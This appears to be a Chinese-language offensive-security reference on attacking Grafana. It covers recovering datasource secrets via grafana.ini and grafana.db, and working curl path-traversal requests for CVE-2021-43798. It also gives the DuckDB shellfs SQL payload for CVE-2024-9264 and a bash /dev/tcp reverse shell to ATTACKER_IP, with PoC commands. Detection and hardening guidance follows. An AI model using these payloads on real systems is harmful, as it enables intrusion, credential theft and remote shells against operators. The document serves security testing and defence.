---
attack_surface: [配置缺陷, 信息泄露, 注入类]
impact: [远程代码执行, 信息泄露, 权限提升]
risk_level: 严重
prerequisites:
  - Grafana 部署结构：grafana.ini、grafana.db、provisioning 目录
  - 有效会话（VIEWER 及以上），或匿名访问已开启
  - CVE-2024-9264 场景需 expressions.enabled=true 且服务器 PATH 中存在 duckdb
related_techniques:
  - path-traversal
  - file-inclusion
  - ssrf
  - command-injection
  - client-side-path-traversal
  - open-redirect
difficulty: 中级
tools:
  - curl
  - jq
  - sqlite3
  - Burp Suite
  - nollium/CVE-2024-9264
---

# Grafana — 数据源秘密回收、插件路径穿越与 SQL Expressions RCE

> 关联文档：[文件包含与路径遍历](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md) · [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) · [客户端路径遍历](../../User%20input/Reflected%20Values/Client%20Side%20Path%20Traversal/README.md) · [开放重定向](../../User%20input/Reflected%20Values/Open%20Redirect/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Grafana 是把数据源、仪表盘、告警与插件集中在同一 Web 平台的产品，默认安装会把 `grafana.ini`、`grafana.db` 与 provisioning YAML 留在固定路径，数据源秘密则由 `secret_key` 派生的密钥加密。典型攻击链是在拥有 VIEWER 会话或匿名访问已开启时，先枚举数据源与内网端点，再读取 `grafana.ini`/`grafana.db` 回收 `secret_key` 与凭据，最后经插件静态路由穿越或 SQL Expressions 升级为任意文件读取与命令执行。本文名词：`jsonData` 是浏览器可见的数据源配置，`secureJsonData` 是服务端加密的数据源秘密，`secret_key` 是信封加密的主密钥，SQL Expressions 是把表达式交给 DuckDB 执行的实验特性，shellfs 是通过管道虚拟文件执行命令的 DuckDB 社区扩展。

## 1.1 攻击面

| 攻击面 | 入口 | 认证要求 | 直接后果 |
|---|---|---|---|
| 主机文件与配置 | `/etc/grafana/grafana.ini`、`/var/lib/grafana/grafana.db`、`/etc/grafana/provisioning/`、`/var/lib/grafana/plugins` | 主机文件读取或本地访问 | 管理员凭据、`secret_key`、OAuth/SMTP 凭据、数据源秘密 |
| 数据源配置泄露 | `jsonData`、`window.grafanaBootData` | VIEWER 会话或匿名访问 | 内网主机、租户、认证方式、URL 等侦察数据 |
| 插件攻击面 | `GET /api/plugins`、第三方插件 | 未给出 | SSRF、内网触达、把其他漏洞放大为 full-read SSRF |
| 插件静态路由穿越 | `/public/plugins/<plugin-id>/` | 无需认证（CVE-2021-43798） | 任意文件读取，含 `grafana.ini` |
| SQL Expressions | 数据源查询与表达式入口 | VIEWER 及以上（CVE-2024-9264） | 以 Grafana 进程用户执行命令、本地文件读取 |

## 1.2 分类依据

按攻击者起点分三层：

- **主机与后渗透层**：`grafana.ini`、`grafana.db`、provisioning 文件与插件目录收集的是「已经能读文件或已有会话」之后的凭据与秘密。这一层的核心不是单个 CVE，而是 `secret_key` 与 `grafana.db` 必须成对出现才能解密数据源秘密。
- **服务端漏洞层**：插件静态路由穿越（CVE-2021-43798）是预认证文件读取，SQL Expressions（CVE-2024-9264）是认证后 RCE/LFI。两者都以 Grafana 自身的路由或查询处理为信任边界，与前一层的「拿到文件后回收」构成上下游关系。
- **客户端层**：CVE-2025-4123 把客户端路径穿越与开放重定向组合成 XSS，并在安装 Image Renderer 时升级为 full-read SSRF；公告已给出修复版本，详见 0x08。

插件攻击面横跨前两层：`GET /api/plugins` 是侦察入口，第三方插件代理 HTTP 或读写本地文件/数据库则扩大了 Grafana 的内网可达面。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 版本与构建信息

`GET /api/health` 返回 JSON，其中包含 `commit`、`database` 与 `version` 字段。先收集这三个字段，把具体构建映射到安全公告，再决定测试哪些版本相关漏洞。完整命令见 6.1.2。

### 2.1.2 可枚举面

| 检查项 | 位置或请求 | 能确认什么 |
|---|---|---|
| 构建版本 | `GET /api/health` | `commit`、`database`、`version` |
| 插件清单 | `GET /api/plugins`（命令见 5.1.2）；`/var/lib/grafana/plugins` | 已安装插件与第三方插件 |
| 数据源配置 | `window.grafanaBootData`（浏览器 DevTools） | VIEWER 或匿名访问即可见的 `jsonData` |
| 主机文件 | `/etc/grafana/grafana.ini`、`/var/lib/grafana/grafana.db`、`/etc/grafana/provisioning/` | 凭据、`secret_key`、数据源与插件配置 |
| SQL Expressions | Admin settings（见 2.1.3） | `expressions.enabled` 是否为 true |

### 2.1.3 SQL Expressions 前置确认

在 UI 或 API 中查看 Admin settings（Swagger：`/swagger-ui`，端点 `/api/admin/settings`），确认：

- `expressions.enabled` 为 true；
- 可选：版本、数据源类型与通用加固设置。

官方配置文档中 `[expressions] enabled` 默认为 true，只有显式设为 false 才会关闭 [9]。

若已有主机 shell，执行 `which duckdb` 必须能解析到路径，否则 7.1.2 的手动利用链不成立。

两处对权限的描述并不一致：利用侧要求 VIEWER 及以上，前置确认却需要访问 Admin settings；非管理员无法用 `/api/admin/settings` 判定 `expressions.enabled`，需要改用其他确认方式或由管理员配合；公告确认 VIEWER 及以上即可利用 [1]。

## 2.2 前置条件与限制

| 场景 | 前置条件 | 限制与边界 |
|---|---|---|
| 主机文件与配置回收 | 能读取 Grafana 主机的文件系统或备份 | 路径随安装方式变化；可读范围受运行 Grafana 的 OS 用户权限限制 |
| 数据源秘密解密 | 同时拿到 `grafana.db` 与 `secret_key` | 只有其中一项无法解密 `secureJsonData`；迁移或重放数据库时必须保持同一 `secret_key` |
| 插件 SSRF | 安装并启用受影响插件（Infinity `< 3.4.1`） | Infinity 为 CVE-2025-8341（修复于 3.4.1）；Image Renderer 的 full-read SSRF 见 CVE-2025-4123（0x08） |
| 插件静态路由穿越 | 目标为 8.0.0-beta1 到 8.3.0；插件 ID 属于已安装插件 | 预认证；反向代理或 WAF 可能归一化路径；容器内文件路径可能不同 |
| SQL Expressions | VIEWER 及以上会话；`expressions.enabled = true`；服务器 PATH 中存在 `duckdb` | 服务器需能获取 DuckDB community 扩展；`/dev/tcp` 依赖 bash；受影响 11.0.0–11.0.5、11.1.0–11.1.6、11.2.0–11.2.1，修复版本见 7.1.1 [1] |
| CVE-2025-4123 客户端链 | 客户端路径穿越 + 开放重定向；安装 Image Renderer 时可 full-read SSRF | 公告给出修复版本；默认 CSP 的 connect-src 会阻挡 XSS；公告未公开 payload |

---

# 0x03 主机文件与配置收集

## 3.1 默认安装的敏感文件与平台内能力

### 3.1.1 机制

Debian/RPM 安装的主配置通常是 `/etc/grafana/grafana.ini`，其中可能包含 `admin_user`、`admin_password`、`secret_key`、OAuth 设置、SMTP 凭据与 renderer token [9]。这些软件包的默认 SQLite 数据库路径是 `/var/lib/grafana/grafana.db`；容器与自定义安装可能覆盖该路径 [9]。

获得主机访问后，provisioning 文件同样值得收集 [4]：

- `/etc/grafana/provisioning/datasources/*.yaml`
- `/etc/grafana/provisioning/plugins/*.yaml`

provisioning 文件支持环境变量展开，泄露的 YAML 往往同时暴露秘密与其背后的环境变量名。

已安装插件通常位于 `/var/lib/grafana/plugins`，除非 `paths.plugins` 被修改 [9]。

在平台内，按角色不同可以邀请用户、生成 API key / 服务账号令牌、列出插件或安装新插件。

浏览器侧同样可收集：Grafana 会把非秘密的数据源配置暴露给前端；如果拥有 VIEWER 会话或匿名访问已开启，可在 DevTools 中检查 `window.grafanaBootData` [2]。

### 3.1.2 怎么用

1. 读取 `grafana.ini`，取出 `admin_user`、`admin_password`、`secret_key` 以及 OAuth/SMTP 相关配置。
2. 取得 `grafana.db` 与 provisioning 文件，按 0x04 的流程回收数据源秘密。
3. 检查 `/var/lib/grafana/plugins` 与插件配置，定位第三方插件。
4. 在 UI 内按当前角色尝试邀请用户、生成 API key / 服务账号令牌、列出或安装插件。
5. 有浏览器会话时检查 `window.grafanaBootData` 中的 `jsonData`。

在主机上用 sqlite3 打开 `grafana.db`，执行以下命令枚举数据源、用户与仪表盘。`.tables` 与 `.schema` 是 sqlite3 交互式 CLI 命令，不是标准 SQL；原文代码块标为 `sql`，此处按命令语言标为 `text`，命令内容未改。

```text
.tables
.schema data_source
SELECT id,org_id,name,type,url,access,is_default,json_data FROM data_source;
SELECT id,org_id,uid,login,email,is_admin FROM user;
SELECT id,org_id,uid,name,slug FROM dashboard;
```

### 3.1.3 条件与失败场景

- 需要主机文件读取或本地访问；纯 Web 请求读不到这些文件。
- 默认路径只适用于 Debian/RPM 包：容器与自定义安装可能覆盖 `grafana.db` 位置，`paths.plugins` 也可能改掉插件目录。
- 可读范围由运行 Grafana 的 OS 用户权限决定；无权限的文件读取失败，需要其他提权路径。
- SQLite 的表与列随版本演进；依赖固定列名前先用 `.tables` 与 `.schema` 核对。
- `grafana.ini` 中的 `admin_password` 是否可用于登录取决于实际配置；不要把文件读取结果直接当作可用凭据，逐一验证。
- 浏览器只暴露非秘密配置；`secureJsonData` 不会出现在 `window.grafanaBootData` 中。

---

# 0x04 数据源秘密回收：jsonData、secureJsonData 与 secret_key

## 4.1 数据源配置与信封加密

### 4.1.1 机制

Grafana 把浏览器可读的配置与加密秘密分开 [2]：

- `jsonData` 对浏览器中的用户可见，通常足以枚举内网主机、租户、认证方式、header 名称、AWS region、Elasticsearch index、Loki tenant、Prometheus URL 等侦察数据。
- `secureJsonData` 在服务端加密，数据源保存后浏览器无法再读取。

从 Grafana v9 起，数据库秘密使用信封加密 [3]：Grafana 用数据加密密钥（DEK）加密秘密，DEK 再由从 `secret_key` 派生的密钥加密密钥（KEK）保护。从攻击者视角，`grafana.db` 与 `secret_key` 是要一起偷走的一对。

### 4.1.2 怎么用

后渗透流程为四步：

1. 转储 `grafana.ini`，恢复 `secret_key`。
2. 收集 `grafana.db` 与 provisioning 文件。
3. 枚举数据源与插件配置，寻找可复用的凭据与内部端点。
4. 如果要迁移数据库或在另一 Grafana 实例中重放，保持同一 `secret_key`，否则已存的数据源密码与令牌无法正确解密 [3]。

第 1、2 步依赖 0x03 的主机文件访问；浏览器侧只能用 `jsonData` 做侦察，拿不到 `secureJsonData` 的明文。

### 4.1.3 条件与失败场景

- 解密数据源秘密必须同时具备 `grafana.db` 与对应 `secret_key`；缺少任一都失败。
- 把数据库迁移或重放到另一实例时，若 `secret_key` 不同，已存的数据源密码与令牌无法正确解密。
- 信封加密从 v9 起生效；更早版本的行为不在该机制描述内 [3]。
- 官方 Docker 镜像内置默认 `secret_key`（Cycode 文章给出的值为 `SW2YcwTIb9zpOOhoPsMm`）；容器部署未覆盖该值时，拿到 `grafana.db` 即可解密数据源秘密 [5]。生成新密钥可用 `GF_SECURITY_SECRET_KEY=$(openssl rand -base64 32)` 覆盖 [5]；轮换按官方数据库加密文档的 `grafana cli admin secrets-migration` 流程执行 [3]。
- `jsonData` 不是秘密，但足以暴露内网拓扑；其价值取决于目标环境。
- 数据源凭据能否复用取决于目标系统与凭据类型，回收后需逐项验证。

---

# 0x05 插件攻击面

## 5.1 插件枚举与第三方插件的网络触达

### 5.1.1 机制

把插件当作目标的一部分，而不是脚注：

- 旧版或第三方插件经常扩大 Grafana 的内网可达面，因为它们代理 HTTP 请求，或与本地文件/数据库交互 [5]。SSRF 的通用机制见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md)。
- 近期例子包括 Infinity 插件的 SSRF（`< 3.4.1`），以及 Image Renderer 插件把其他漏洞放大为 full-read SSRF 的滥用路径。
- 两条现在都有公告可依：Infinity 的 allow-list 绕过 SSRF 为 CVE-2025-8341（影响 `< 3.4.1`，修复于 3.4.1）[5]；Image Renderer 的 full-read SSRF 是 CVE-2025-4123 的利用后果（见 0x08）[13]。

### 5.1.2 怎么用

从文件系统、UI 或 API 枚举插件。API 方式：

```bash
curl -s http://grafana.target/api/plugins | jq '.[].id'
```

`grafana.target` 是示例占位主机，测试时替换为目标地址。

### 5.1.3 条件与失败场景

- `GET /api/plugins` 所需角色未给出；匿名请求被拒时需要有效会话。
- Infinity SSRF 需要目标安装并启用该插件，且 Grafana 能向被攻击地址发起出站请求；版本必须落在 `< 3.4.1`。
- Infinity 已有 CVE-2025-8341 与修复版本 3.4.1，可按版本判定 [5]；Image Renderer 的放大链见 CVE-2025-4123（0x08），其自身无独立版本范围 [13]。
- 第三方插件的行为差异很大；不是所有插件都代理 HTTP 或访问本地资源。
- 从 `/var/lib/grafana/plugins` 枚举需要主机文件访问；仅有 Web 会话时以 `/api/plugins` 与 UI 为准。

---

# 0x06 版本探测与插件静态路由路径穿越（CVE-2021-43798）

## 6.1 `/public/plugins/<plugin-id>/` 静态路由穿越

### 6.1.1 机制

该文件读取是[服务端路径穿越](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)的产品特定形式。

- `GET /api/health` 返回含 `commit`、`database`、`version` 字段的 JSON，用于在测试版本相关漏洞前把具体构建映射到公告 [12]。
- Grafana 从 `/public/plugins/<plugin-id>/` 提供插件静态文件。插件 ID 必须属于已安装插件；每个实例都自带 `alertlist`、`annolist`、`barchart`、`dashlist`、`prometheus`、`mysql`、`postgres`、`loki`、`text` 等内置插件，因此无需先枚举插件 [10]。
- 客户端或反向代理可能在 Grafana 看到请求前归一化穿越段；在受影响版本上，未归一化的插件静态路径可能暴露本地文件 [10]。
- 该预认证文件读取为 CVE-2021-43798（8.0.0-beta1 到 8.3.0）。反向代理可能归一化路径，从而掩盖底层问题 [10]。读取 `grafana.ini` 与 `grafana.db` 后，按 0x04 继续回收数据源秘密。

### 6.1.2 怎么用

```bash
curl -s http://grafana.target/api/health
curl -s --path-as-is "http://grafana.target/public/plugins/alertlist/../../../../../../../../etc/passwd"
curl -s --path-as-is "http://grafana.target/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"
```

`grafana.target` 是示例占位主机；`--path-as-is` 用于阻止 curl 自行归一化 `..` 段。

### 6.1.3 条件与失败场景

- 仅 8.0.0-beta1 到 8.3.0 受影响；修复版本为 8.0.7、8.1.8、8.2.7、8.3.1 [10]。
- 漏洞为预认证，但反向代理、WAF 或客户端可能归一化 `..`，使请求在到达 Grafana 前失效；测试直连 Grafana 与经代理两条路径。
- 路径穿越深度需要按目标目录层级调整；固定 8 层 `../` 不保证在所有安装路径下命中。
- 容器与自定义安装的 `/etc/grafana/grafana.ini` 路径可能不同。
- 插件 ID 必须属于已安装插件；内置插件可作为稳定入口，但被裁剪的镜像可能不含某些插件。
- Grafana 进程用户的可读范围决定能读到哪些文件。

---

# 0x07 CVE-2024-9264 — SQL Expressions（DuckDB shellfs）认证后 RCE / LFI

## 7.1 SQL Expressions 与 DuckDB shellfs

### 7.1.1 机制

Grafana 的实验性 SQL Expressions 特性可以求值嵌入用户可控文本的 DuckDB 查询。净化不足允许攻击者串联多条 DuckDB 语句并加载社区扩展 shellfs，后者通过管道支撑的虚拟文件暴露 shell 命令 [1] [6]。

影响面 [1]：

- 任意已认证的 VIEWER 或更高角色用户，能够以 Grafana OS 用户身份执行代码（通常是 `grafana`；容器内有时是 root），或执行本地文件读取。公开 PoC 作者注明：任意命令执行仅在 Grafana 11.0.0 上成立；文件读取在所有受影响版本上成立 [7]。
- 真实部署中常见的两个前置条件：
  - SQL Expressions 已启用：`expressions.enabled = true`
  - 服务器 PATH 中存在 `duckdb` 二进制

公告指出，Grafana 发行版默认不安装 `duckdb` [1]；PoC README 补充，需管理员手动安装并加入 Grafana 的 `$PATH` [7]；因此默认部署通常不满足该前置。

该漏洞自 Grafana 11.0.0 起出现；受影响版本为 11.0.0–11.0.5、11.1.0–11.1.6、11.2.0–11.2.1（据 PoC README）；修复版本为 11.0.5+security-01、11.0.6+security-01、11.1.6+security-01、11.1.7+security-01、11.2.1+security-01、11.2.2+security-01 [1][7]。

### 7.1.2 怎么用（payload 原样）

先按 2.1.3 确认 `expressions.enabled` 为 true、宿主机上 `which duckdb` 有结果。利用流程为两条查询 [7]：

1. 安装并加载 shellfs 扩展，执行命令，把合并后的输出通过管道重定向到临时文件；
2. 用 `read_blob` 读回临时文件。

传给 DuckDB 的 SQL Expressions payload 示例：

```sql
-- 1) Prepare shellfs and run command
SELECT 1; INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('CMD >/tmp/grafana_cmd_output 2>&1 |');
-- 2) Read the output back
SELECT content FROM read_blob('/tmp/grafana_cmd_output');
```

把 `CMD` 替换为所需命令。做文件读取（LFI）时，可以改用 DuckDB 的文件函数读取本地文件。

反弹 shell 一行示例：

```bash
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"
```

把它作为 `CMD` 嵌入第一条查询，同时在监听端执行 `nc -lnvp 443`。

公开 PoC（基于 cfreal 的 ten 框架）是 nollium/CVE-2024-9264 [7]，框架本身见 [8]。

运行前需安装依赖：`pip install -r requirements.txt`（ten、psycopg2-binary）[7]。

用法示例（示例中的 `grafana.target` 同样是占位主机）：

```bash
# Confirm execution context and UID
python3 CVE-2024-9264.py -u <USER> -p <PASS> -c id http://grafana.target
# Launch a reverse shell
python3 CVE-2024-9264.py -u <USER> -p <PASS> \
  -c 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"' \
  http://grafana.target
```

如果输出显示 `uid=0(root)`，说明 Grafana 进程以 root 运行。不要假设所有容器默认如此。

### 7.1.3 条件与失败场景

- 需要已认证且角色为 VIEWER 或更高；低权限或匿名场景是否可用取决于实例的角色与匿名访问配置。
- 公开 PoC 注明命令执行仅限 11.0.0；11.1/11.2 的受影响版本可做文件读取，命令执行需先自行验证 [7]。
- `expressions.enabled` 必须为 true；未启用时该路径不成立。
- 服务器 PATH 中必须有 `duckdb` 二进制（发行版默认不含 [1]；需管理员手动安装并加入 `$PATH` [7]）。
- `INSTALL shellfs FROM community` 需要服务器能获取 DuckDB community 扩展；离线或出站受限时第一步失败。
- `read_csv('... |')` 的管道执行依赖 shell；承载 shell 的类型与可用性随系统变化。
- 反弹 shell 依赖 bash 与 `/dev/tcp`；目标使用其他 shell 或无 `/dev/tcp` 时该 payload 失败，需要换用其他执行方式。
- 出站被过滤时反弹 shell 不回连；443 出站被限时改用其他端口或通道。
- `uid=0(root)` 只说明该进程以 root 运行，不代表所有容器默认 root。
- LFI 走 DuckDB 文件函数，具体函数与 payload 未给出；需按目标 DuckDB 版本自行构造。
- Quick Checks 需要 Admin settings 访问权限，而利用只需 VIEWER；无法访问 admin 接口不意味着漏洞不存在，两处权限描述以公告为准：公告明确 VIEWER 及以上即可利用 [1]。
- 受影响与修复版本见 7.1.1 [1]。

---

# 0x08 CVE-2025-4123：客户端路径穿越 + 开放重定向链

## 8.1 机制与影响

Grafana 安全公告 CVE-2025-4123（High，CVSS 7.6，2025-05-21）指出，客户端路径穿越与开放重定向组合后，可把用户重定向到托管前端插件的站点并执行任意 JavaScript；该链不要求 editor 权限，开启匿名访问时 XSS 即可触发。若安装了 Grafana Image Renderer 插件，开放重定向还可被用于 full-read SSRF。公告同时指出，默认 CSP 的 `connect-src` 指令会阻挡该 XSS [13]。

修复版本：10.4.18+security-01、11.2.9+security-01、11.3.6+security-01、11.4.4+security-01、11.5.4+security-01、11.6.1+security-01、12.0.0+security-01；公告未单列受影响版本下界 [13]。

通用技术参考：

- [客户端路径遍历](../../User%20input/Reflected%20Values/Client%20Side%20Path%20Traversal/README.md)
- [开放重定向](../../User%20input/Reflected%20Values/Open%20Redirect/README.md)

## 8.2 适用落点与限制

- 源给出的可套用落点：插件资源、dashboard 脚本加载器、token 轮换重定向；公告未逐一确认这些 Grafana 路径，需按目标版本的路由与参数自行验证。
- 公告未公开 payload；先确认目标版本低于对应修复版本，再套用通用的客户端路径穿越/开放重定向技术。
- 默认 CSP 的 `connect-src` 指令会阻挡 XSS 链；修改过 CSP 或非默认配置时需重新评估。
- 安装 Image Renderer 时，开放重定向可造成 full-read SSRF；Image Renderer 本身没有独立的版本范围，修复随 Grafana 的 CVE-2025-4123 补丁。

---

# 0x09 防御与工具

## 9.1 检测

| 检测点 | 方法 | 说明 |
|---|---|---|
| 版本盘点 | `GET /api/health` 收集 `commit`/`version`，对照公告 | 覆盖 CVE-2021-43798 与 CVE-2024-9264 的版本核对 |
| 插件静态路由穿越 | 检索 `/public/plugins/` 路径中含 `..` 的请求，尤其是 `--path-as-is` 风格 | 反向代理若归一化路径，日志中可能看不到原始序列，需看前置代理日志 |
| CVE-2025-4123 客户端链 | 监控含客户端路径穿越/开放重定向特征的插件资源与跳转请求；检查 CSP 的 connect-src 是否被放宽 | 与 Image Renderer 的 full-read SSRF 相关 |
| 插件枚举与安装 | 监控 `GET /api/plugins`、插件上传与安装操作 | 关注非预期第三方插件与非管理员操作 |
| SQL Expressions | 审计 `expressions.enabled` 配置变更；监控 DuckDB 进程、community 扩展下载与 `/tmp/grafana_cmd_output` | 该文件是该利用链的默认落盘路径 |
| 数据源与令牌 | 审计数据源配置变更、API key / 服务账号令牌创建 | `jsonData`/`secureJsonData` 与 provisioning 文件的异常改动 |
| 敏感文件 | 监控 `grafana.ini`、`grafana.db`、`/etc/grafana/provisioning/` 的读取与完整性 | 重点看非 Grafana 进程用户的访问 |
| 出站连接 | 监控 Grafana 主机/容器向外部地址的异常出站 | 覆盖插件 SSRF 与 `INSTALL shellfs FROM community` |

## 9.2 加固

- 升级 Grafana，CVE-2021-43798 修复于 8.0.7、8.1.8、8.2.7、8.3.1，CVE-2024-9264 修复于 11.0.5+security-01、11.0.6+security-01、11.1.6+security-01、11.1.7+security-01、11.2.1+security-01、11.2.2+security-01 [10] [1]。
- 生产环境显式设置 `expressions.enabled = false`（该开关默认为 true [9]），除非确有需要；不需要时移除或限制 PATH 中的 `duckdb` 二进制。
- 限制 Grafana 的出站网络访问，阻断不必要的 community 扩展下载与插件对内外网的任意代理。
- 收紧 `grafana.ini`、`grafana.db` 与 provisioning 文件的权限，避免非 Grafana 用户读取；备份与副本同等对待。
- 保护并定期轮换 `secret_key`；按数据库加密文档执行轮换，怀疑泄露时视为数据源凭据已失陷 [3]。
- 关闭匿名访问；按最小权限分配 VIEWER/EDITOR/ADMIN，避免把 VIEWER 当作低风险角色。
- 对插件做白名单管理，移除未使用插件，限制插件安装权限；Infinity 升级到 3.4.1 及以上（CVE-2025-8341 [5]）；Image Renderer 的 full-read SSRF 随 Grafana 的 CVE-2025-4123 修复，并评估是否禁用渲染器 [13]。
- 反向代理/WAF 对含 `..` 的插件静态路径按拒绝处理，而不是静默归一化；升级后验证穿越路径不再可达。
- 将 provisioning 中的秘密改为安全的注入方式，避免 YAML 与环境变量同时泄露。

## 9.3 工具

- `curl`：`/api/health` 探测与 `--path-as-is` 路径穿越测试，命令见 6.1.2。
- `jq`：解析 `/api/plugins` 响应，命令见 5.1.2。
- `sqlite3`：打开 `grafana.db` 执行 3.1.2 的查询。
- nollium/CVE-2024-9264 PoC 与 cfreal/ten 框架：见 [7]、[8]。
- nuclei 模板：CVE-2021-43798 检测模板见 [11]。
- Burp Suite：改写与重放穿越路径、观察插件枚举与 SQL Expressions 请求。
- Swagger UI（`/swagger-ui`）与 `/api/admin/settings`：确认 `expressions.enabled` 等管理设置。

## 参考资料

- [1] [Grafana 安全公告 — CVE-2024-9264（SQL Expressions RCE/LFI）](https://grafana.com/security/security-advisories/cve-2024-9264/)
- [2] [Grafana 文档 — 数据源插件认证（`jsonData`、`secureJsonData`、`window.grafanaBootData`）](https://grafana.com/developers/plugin-tools/how-to-guides/data-source-plugins/add-authentication-for-data-source-plugins)
- [3] [Grafana 文档 — 配置数据库加密](https://grafana.com/docs/grafana/latest/setup-grafana/configure-security/configure-database-encryption/)
- [4] [Grafana 文档 — Provision Grafana](https://grafana.com/docs/grafana/latest/administration/provisioning/)
- [5] [Cycode — One Plugin Away: Breaking Into Grafana from the Inside](https://cycode.com/blog/one-plugin-away-breaking-into-grafana-from-the-inside/)
- [6] [DuckDB shellfs 社区扩展文档](https://duckdb.org/community_extensions/extensions/shellfs.html)
- [7] [nollium/CVE-2024-9264 PoC](https://github.com/nollium/CVE-2024-9264)
- [8] [cfreal/ten 框架](https://github.com/cfreal/ten)
- [9] [Grafana 文档 — 配置](https://grafana.com/docs/grafana/latest/setup-grafana/configure-grafana/)
- [10] [GitHub Advisory GHSA-8pjx-jj86-j47p — Grafana 路径穿越](https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p)
- [11] [ProjectDiscovery nuclei 模板 — CVE-2021-43798](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-43798.yaml)
- [12] [Grafana 文档 — 其他 HTTP API（health）](https://grafana.com/docs/grafana/latest/developer-resources/api-reference/http-api/api-legacy/other/)
- [13] [Grafana 安全公告 — CVE-2025-4123（前端插件 XSS / 开放重定向 / full-read SSRF）](https://grafana.com/security/security-advisories/cve-2025-4123/)